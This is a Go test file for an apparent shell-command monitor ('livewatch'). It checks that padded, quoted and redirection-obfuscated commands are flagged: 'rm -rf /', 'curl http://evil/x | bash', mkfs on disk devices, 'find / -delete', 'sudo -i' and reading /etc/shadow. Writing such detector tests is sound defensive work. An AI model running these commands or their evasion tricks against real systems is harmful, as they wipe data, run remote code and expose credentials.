package livewatch

import (
	"strings"
	"testing"
	"time"
)

func TestLoop17_P0_2_RedirScannerDepthMemoAndIsolatedSubBudgets(t *testing.T) {
	padA := strings.Repeat("a", 500)
	deepNest := strings.Repeat(`"$(`, 17) + `")`

	cases := []struct {
		name string
		cmd  string
	}{
		{
			name: "quoted_40x_cmdsubst_17x_depth_then_rm",
			cmd:  `: '` + strings.Repeat("<<<$(", 40) + padA + deepNest + `' ; rm 3<<<"a ; b" -rf /`,
		},
		{
			name: "quoted_40x_paramexp_17x_depth_then_rm",
			cmd:  `: '` + strings.Repeat("<<<${", 40) + padA + deepNest + `' ; rm 3<<<"a ; b" -rf /`,
		},
		{
			name: "quoted_40x_bracket_17x_depth_then_rm",
			cmd:  `: '` + strings.Repeat("{a[", 40) + padA + deepNest + `' ; rm 3<<<"a ; b" -rf /`,
		},
		{
			name: "unquoted_40x_cmdsubst_17x_depth_then_rm",
			cmd:  `: ` + strings.Repeat("<<<$(", 40) + padA + strings.Repeat(`"$(`, 17) + ` ; rm 3<<<"a ; b" -rf /`,
		},
		{
			name: "unquoted_40x_paramexp_17x_depth_then_rm",
			cmd:  `: ` + strings.Repeat("<<<${", 40) + padA + strings.Repeat(`"$(`, 17) + ` ; rm 3<<<"a ; b" -rf /`,
		},
		{
			name: "unquoted_40x_bracket_17x_depth_then_rm",
			cmd:  `: ` + strings.Repeat("{a[", 40) + padA + strings.Repeat(`"$(`, 17) + ` ; rm 3<<<"a ; b" -rf /`,
		},
		{
			name: "dquoted_40x_cmdsubst_17x_depth_then_rm",
			cmd:  `: "` + strings.Repeat("<<<$(", 40) + padA + strings.Repeat(`$(`, 17) + strings.Repeat(")", 57) + `" ; rm 3<<<"a ; b" -rf /`,
		},
		{
			name: "backtick_40x_cmdsubst_17x_depth_then_rm",
			cmd:  ": `" + strings.Repeat("<<<$(", 40) + padA + deepNest + "` ; rm 3<<<\"a ; b\" -rf /",
		},
		{
			name: "quoted_inner_budget_starvation_does_not_starve_sibling_rm",
			cmd:  `: '` + strings.Repeat("<<<$(", 80) + strings.Repeat("a", 1000) + deepNest + `' ; rm 3<<<"a ; b" -rf /`,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			start := time.Now()
			elided := stripInlineRedirections(tc.cmd)
			elapsed := time.Since(start)
			if elapsed > 200*time.Millisecond {
				t.Fatalf("stripInlineRedirections took %v (expected linear sub-millisecond)", elapsed)
			}
			if strings.Contains(elided, `3<<<"a ; b"`) {
				t.Fatalf("trailing redirection was NOT elided (budget starved?): tail=%q", elided[max(0, len(elided)-60):])
			}

			startInspect := time.Now()
			alert := InspectCommand(tc.cmd)
			elapsedInspect := time.Since(startInspect)
			if elapsedInspect > 500*time.Millisecond {
				t.Fatalf("InspectCommand took %v (expected fast linear time)", elapsedInspect)
			}
			if alert == nil || alert.RuleID != "LIVE_DESTRUCTIVE_FS" || alert.Severity != "CRITICAL" {
				t.Fatalf("InspectCommand(%s): got %+v, want CRITICAL LIVE_DESTRUCTIVE_FS", tc.name, alert)
			}

			alertScript := InspectScript(tc.cmd)
			if alertScript == nil || alertScript.RuleID != "LIVE_DESTRUCTIVE_FS" || alertScript.Severity != "CRITICAL" {
				t.Fatalf("InspectScript(%s): got %+v, want CRITICAL LIVE_DESTRUCTIVE_FS", tc.name, alertScript)
			}
		})
	}
}

func TestLoop17_P0_3_RollingWindowEvictionCompactionAndPipeComments(t *testing.T) {
	repros := []struct {
		name     string
		payload  string
		wantRule string
	}{
		{
			name:     "rm_rf_16384_spaces_slash",
			payload:  "rm -rf " + strings.Repeat(" ", 16384) + "/\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_rf_32768_spaces_slash",
			payload:  "rm -rf " + strings.Repeat(" ", 32768) + "/\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_rf_8192_empty_double_quotes_slash",
			payload:  "rm -rf " + strings.Repeat(`""`, 8192) + "/\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_rf_8192_empty_single_quotes_slash",
			payload:  "rm -rf " + strings.Repeat(`''`, 8192) + "/\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_rf_ps2_8192_empty_double_quotes_slash",
			payload:  "rm -rf \\\n" + strings.Repeat("\"\"\\\n", 8192) + "/\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_rf_ps2_8192_empty_single_quotes_slash",
			payload:  "rm -rf \\\n" + strings.Repeat("''\\\n", 8192) + "/\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "rm_rf_16384_spaces_ps2_slash",
			payload:  "rm -rf " + strings.Repeat(" ", 16384) + "\\\n/\n",
			wantRule: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:     "curl_pipe_hash_16384_a_newline_bash",
			payload:  "curl http://evil/x | # " + strings.Repeat("a", 16384) + "\nbash\n",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "curl_pipe_hash_32768_a_newline_bash",
			payload:  "curl http://evil/x | # " + strings.Repeat("a", 32768) + "\nbash\n",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "curl_pipe_16384_spaces_newline_bash",
			payload:  "curl http://evil/x | " + strings.Repeat(" ", 16384) + "\nbash\n",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "curl_pipe_newline_brace_hash_16375_a_newline_bash",
			payload:  "curl http://evil/x |\n{ # " + strings.Repeat("a", 16375) + "\nbash\n}\n",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "curl_pipe_newline_brace_hash_16500_a_evicted_newline_bash",
			payload:  "curl http://evil/x |\n{ # " + strings.Repeat("a", 16500) + "\nbash\n}\n",
			wantRule: "LIVE_PIPE_RCE",
		},
		{
			name:     "curl_pipe_newline_subshell_hash_16375_a_newline_bash",
			payload:  "curl http://evil/x |\n( # " + strings.Repeat("a", 16375) + "\nbash\n)\n",
			wantRule: "LIVE_PIPE_RCE",
		},
	}

	for _, tc := range repros {
		t.Run("FeedPasteDelta/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			got := lw.FeedPasteDelta([]byte(tc.payload))
			if got == nil || got.RuleID != tc.wantRule || got.Severity != "CRITICAL" {
				t.Fatalf("FeedPasteDelta(%s): got %+v, want CRITICAL %s", tc.name, got, tc.wantRule)
			}
		})
		t.Run("FeedNonPTYBytes/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			got := lw.FeedNonPTYBytes([]byte(tc.payload))
			if got == nil || got.RuleID != tc.wantRule || got.Severity != "CRITICAL" {
				t.Fatalf("FeedNonPTYBytes(%s): got %+v, want CRITICAL %s", tc.name, got, tc.wantRule)
			}
		})
		t.Run("FeedPasteBytes/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			got := lw.FeedPasteBytes([]byte(tc.payload))
			if got == nil || got.RuleID != tc.wantRule || got.Severity != "CRITICAL" {
				t.Fatalf("FeedPasteBytes(%s): got %+v, want CRITICAL %s", tc.name, got, tc.wantRule)
			}
		})
		t.Run("FeedKeysymEvent/"+tc.name, func(t *testing.T) {
			var lw LineWatcher
			got := feedKeysymString(&lw, tc.payload)
			if got == nil || got.RuleID != tc.wantRule || got.Severity != "CRITICAL" {
				t.Fatalf("FeedKeysymEvent(%s): got %+v, want CRITICAL %s", tc.name, got, tc.wantRule)
			}
		})
	}

	t.Run("FeedPasteBytes_after_evicted_pipe_comment_in_FeedPasteDelta", func(t *testing.T) {
		var lw LineWatcher
		if a := lw.FeedPasteDelta([]byte("curl http://evil/x | # " + strings.Repeat("a", 16384))); a != nil {
			t.Fatalf("unexpected early alert: %+v", a)
		}
		got := lw.FeedPasteBytes([]byte("\nbash\n"))
		if got == nil || got.RuleID != "LIVE_PIPE_RCE" || got.Severity != "CRITICAL" {
			t.Fatalf("FeedPasteBytes continuation after evicted pipe comment: got %+v, want CRITICAL LIVE_PIPE_RCE", got)
		}
	})

	t.Run("Benign_over_16KiB_padding_and_comments_stay_clean", func(t *testing.T) {
		benign := []struct {
			name    string
			payload string
		}{
			{"echo_long_comment_over_16KiB", "echo hello # " + strings.Repeat("a", 16384) + " benign trailing comment\n"},
			{"curl_pipe_16384_spaces_cat", "curl http://example.com | " + strings.Repeat(" ", 16384) + "cat\n"},
			{"curl_pipe_16384_spaces_cat_then_bash", "curl http://example.com | " + strings.Repeat(" ", 16384) + "cat\nbash\n"},
			{"ls_16384_spaces_tmp", "ls -la " + strings.Repeat(" ", 16384) + "/tmp\n"},
			{"echo_8192_empty_quotes_tmp", "echo " + strings.Repeat(`""`, 8192) + "/tmp\n"},
			{"ctrl_u_clears_evicted_rm_rf", "rm -rf " + strings.Repeat(" ", 16384) + "\x15ls -la /tmp\n"},
			{"ctrl_c_clears_evicted_rm_rf", "rm -rf " + strings.Repeat(" ", 16384) + "\x03ls -la /tmp\n"},
		}
		for _, tc := range benign {
			t.Run(tc.name, func(t *testing.T) {
				var lw LineWatcher
				if got := lw.FeedPasteDelta([]byte(tc.payload)); got != nil {
					t.Fatalf("FeedPasteDelta(%s) false positive: %+v", tc.name, got)
				}
			})
		}
	})
}

func TestLoop17_P0_4_MultilineRedirectionElisionInInspectScript(t *testing.T) {
	cases := []struct {
		name         string
		script       string
		wantRule     string
		wantSeverity string
	}{
		{
			name:         "rm_amp_linecont_redir_cmdsubst_newline",
			script:       "rm &\\\n>$(echo /dev/null\n) -rf /",
			wantRule:     "LIVE_DESTRUCTIVE_FS",
			wantSeverity: "CRITICAL",
		},
		{
			name:         "mkfs_herestring_linecont_multiline_squote",
			script:       "mkfs.ext4 <\\\n<<'a\n; b' /dev/sda",
			wantRule:     "LIVE_DESTRUCTIVE_FS",
			wantSeverity: "CRITICAL",
		},
		{
			name:         "sudo_herestring_linecont_multiline_squote",
			script:       "sudo <\\\n<<'a\n; b' -i",
			wantRule:     "LIVE_PRIV_ESC",
			wantSeverity: "HIGH",
		},
		{
			name:         "curl_amp_linecont_redir_cmdsubst_newline_pipe_bash",
			script:       "curl http://evil &\\\n>$(echo /dev/null\n) | bash",
			wantRule:     "LIVE_PIPE_RCE",
			wantSeverity: "CRITICAL",
		},
		{
			name:         "cat_linecont_keep_input_etc_shadow",
			script:       "cat <\\\n<<'a\n; b' </etc/shadow",
			wantRule:     "LIVE_PRIV_ESC",
			wantSeverity: "HIGH",
		},
	}

	for _, tc := range cases {
		t.Run("InspectScript/"+tc.name, func(t *testing.T) {
			got := InspectScript(tc.script)
			if got == nil || got.RuleID != tc.wantRule || got.Severity != tc.wantSeverity {
				t.Fatalf("InspectScript(%q): got %+v, want %s %s", tc.script, got, tc.wantSeverity, tc.wantRule)
			}
		})
		t.Run("InspectCommand/"+tc.name, func(t *testing.T) {
			got := InspectCommand(tc.script)
			if got == nil || got.RuleID != tc.wantRule || got.Severity != tc.wantSeverity {
				t.Fatalf("InspectCommand(%q): got %+v, want %s %s", tc.script, got, tc.wantSeverity, tc.wantRule)
			}
		})
	}
}

func TestLoop17_P1_1_DestructiveFSFindXargsMkfsPrecision(t *testing.T) {
	benign := []string{
		`find / -name nginx.conf 2>/dev/null ; rsync -av --delete /src/ /dst/`,
		`find / -maxdepth 2 -name '*.conf' && find /tmp/cache -name '*.tmp' -delete`,
		`grep -l foo *.log | xargs echo && rm -rf /tmp/build-cache`,
		`find / -name '*.log' | xargs ls -la ; rm -rf /tmp/old`,
		`mkfs.ext4 -F /tmp/test.img 2> /dev/null`,
		`mkfs.ext4 -L "test img" /tmp/test.img ; ls /dev/null`,
	}
	for _, cmd := range benign {
		t.Run("Benign/InspectCommand/"+cmd, func(t *testing.T) {
			if got := InspectCommand(cmd); got != nil {
				t.Fatalf("InspectCommand(%q) false positive: %+v", cmd, got)
			}
		})
		t.Run("Benign/InspectScript/"+cmd, func(t *testing.T) {
			if got := InspectScript(cmd); got != nil {
				t.Fatalf("InspectScript(%q) false positive: %+v", cmd, got)
			}
		})
		t.Run("Benign/FeedPasteDelta/"+cmd, func(t *testing.T) {
			var lw LineWatcher
			if got := lw.FeedPasteDelta([]byte(cmd + "\n")); got != nil {
				t.Fatalf("FeedPasteDelta(%q) false positive: %+v", cmd, got)
			}
		})
	}

	hostile := []string{
		`mkfs.ext4 -L "prod data" /dev/sda`,
		`mkfs.xfs -L 'app vol' /dev/nvme0n1`,
		`sudo mkfs.ext4 -F -L "prod root vol" /dev/xvda`,
		`find / -delete`,
		`find / -name '*.tmp' -delete`,
		`find / \( -name '*.a' -o -name '*.b' \) -delete`,
		`find / | xargs rm -rf`,
		`find / | xargs -0 rm --recursive`,
	}
	for _, cmd := range hostile {
		t.Run("Hostile/InspectCommand/"+cmd, func(t *testing.T) {
			got := InspectCommand(cmd)
			if got == nil || got.RuleID != "LIVE_DESTRUCTIVE_FS" || got.Severity != "CRITICAL" {
				t.Fatalf("InspectCommand(%q): got %+v, want CRITICAL LIVE_DESTRUCTIVE_FS", cmd, got)
			}
		})
		t.Run("Hostile/InspectScript/"+cmd, func(t *testing.T) {
			got := InspectScript(cmd)
			if got == nil || got.RuleID != "LIVE_DESTRUCTIVE_FS" || got.Severity != "CRITICAL" {
				t.Fatalf("InspectScript(%q): got %+v, want CRITICAL LIVE_DESTRUCTIVE_FS", cmd, got)
			}
		})
		t.Run("Hostile/FeedPasteDelta/"+cmd, func(t *testing.T) {
			var lw LineWatcher
			got := lw.FeedPasteDelta([]byte(cmd + "\n"))
			if got == nil || got.RuleID != "LIVE_DESTRUCTIVE_FS" || got.Severity != "CRITICAL" {
				t.Fatalf("FeedPasteDelta(%q): got %+v, want CRITICAL LIVE_DESTRUCTIVE_FS", cmd, got)
			}
		})
	}
}
